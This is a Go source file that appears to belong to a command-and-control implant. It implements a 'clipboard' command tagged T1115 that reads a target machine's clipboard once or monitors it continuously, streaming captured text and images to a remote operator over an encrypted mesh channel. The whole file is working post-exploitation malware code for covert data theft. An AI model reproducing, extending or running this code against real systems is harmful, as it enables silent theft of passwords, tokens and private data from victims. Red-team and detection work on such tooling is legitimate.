//go:build !nocap_media

package command

import (
	"context"
	"fmt"
	"strconv"
	"strings"
	"sync"

	"internal/sync-mesh/pkg/clipboard"
	"internal/sync-mesh/pkg/node"
)

// ClipboardCommand captures the target's clipboard (T1115). Two modes:
//
//	get                 one-shot: read the clipboard once and return the content
//	monitor [interval]  async: poll for changes and stream each one up the mesh
//	                    (interval in seconds, default 5; optional `--max N` cap)
//	stop                stop this operator's monitor session
//
// The native command deliberately supersedes the upstream clipboard-monitor BOF:
// the COFF loader is synchronous and output-buffered (no BeaconWakeup / stop-job
// event), so a true async monitor can only be delivered natively — here it runs
// as a goroutine job that streams over a PSK-derived mesh stream (mirrors screen).
type ClipboardCommand struct {
	node     *node.Node
	sessions map[string]context.CancelFunc
	mu       sync.Mutex
}

func NewClipboardCommand(n *node.Node) *ClipboardCommand {
	return &ClipboardCommand{
		node:     n,
		sessions: make(map[string]context.CancelFunc),
	}
}

func (c *ClipboardCommand) Name() string        { return "clipboard" }
func (c *ClipboardCommand) Description() string { return "Read or monitor the clipboard (T1115)" }

func (c *ClipboardCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	fields := strings.Fields(strings.TrimSpace(rawArgs))
	sub := "get"
	if len(fields) > 0 {
		sub = strings.ToLower(fields[0])
		fields = fields[1:]
	}

	switch sub {
	case "get", "read", "once":
		return c.doGet()

	case "monitor", "watch":
		return c.doMonitor(ctx, fields)

	case "stop":
		sourcePeer, _ := ctx.Value("source_peer").(string)
		c.Stop(sourcePeer)
		return "clipboard monitor stopped", nil

	default:
		return "", fmt.Errorf("unknown subcommand %q (use: get | monitor [interval] | stop)", sub)
	}
}

func (c *ClipboardCommand) doGet() (string, error) {
	snap, err := clipboard.Read()
	if err != nil {
		return "", err
	}
	switch snap.Kind {
	case clipboard.KindText:
		if snap.Text == "" {
			return "clipboard: empty text", nil
		}
		return snap.Text, nil
	case clipboard.KindImage:
		if snap.ImageB64 == "" {
			return "clipboard: image present but could not be read" + noteSuffix(snap.Note), nil
		}
		// Return a self-describing block so the web UI / REPL can offer the bytes
		// without flooding: header line + base64 payload (a .bmp on Windows).
		return fmt.Sprintf("[image %d bytes, base64 bmp]%s\n%s", snap.Bytes, noteSuffix(snap.Note), snap.ImageB64), nil
	case clipboard.KindEmpty:
		return "clipboard: empty" + noteSuffix(snap.Note), nil
	case clipboard.KindUnsupported:
		return "clipboard: unsupported" + noteSuffix(snap.Note), nil
	default:
		return "clipboard: unknown state", nil
	}
}

func (c *ClipboardCommand) doMonitor(ctx context.Context, args []string) (string, error) {
	sourcePeer, _ := ctx.Value("source_peer").(string)
	if sourcePeer == "" {
		return "", fmt.Errorf("no source peer")
	}

	interval := 5
	maxEntries := 0
	for i := 0; i < len(args); i++ {
		a := args[i]
		switch {
		case a == "--max" && i+1 < len(args):
			if v, err := strconv.Atoi(args[i+1]); err == nil && v > 0 {
				maxEntries = v
			}
			i++
		default:
			if v, err := strconv.Atoi(a); err == nil && v > 0 {
				interval = v
			}
		}
	}

	// One monitor session per operator — restart cleanly if one is already running.
	c.mu.Lock()
	if cancel, ok := c.sessions[sourcePeer]; ok {
		cancel()
		delete(c.sessions, sourcePeer)
	}
	c.mu.Unlock()

	streamCtx, cancel := context.WithCancel(c.node.Context())
	if err := clipboard.StartMonitor(streamCtx, c.node, sourcePeer, interval, maxEntries); err != nil {
		cancel()
		return "", err
	}

	c.mu.Lock()
	c.sessions[sourcePeer] = cancel
	c.mu.Unlock()

	msg := fmt.Sprintf("monitoring clipboard (interval %ds", interval)
	if maxEntries > 0 {
		msg += fmt.Sprintf(", max %d entries", maxEntries)
	}
	msg += ") — changes stream to the operator; `clipboard stop` to end"
	return msg, nil
}

func (c *ClipboardCommand) Stop(peerID string) {
	c.mu.Lock()
	defer c.mu.Unlock()
	if cancel, ok := c.sessions[peerID]; ok {
		cancel()
		delete(c.sessions, peerID)
	}
}

func noteSuffix(note string) string {
	if note == "" {
		return ""
	}
	return " (" + note + ")"
}
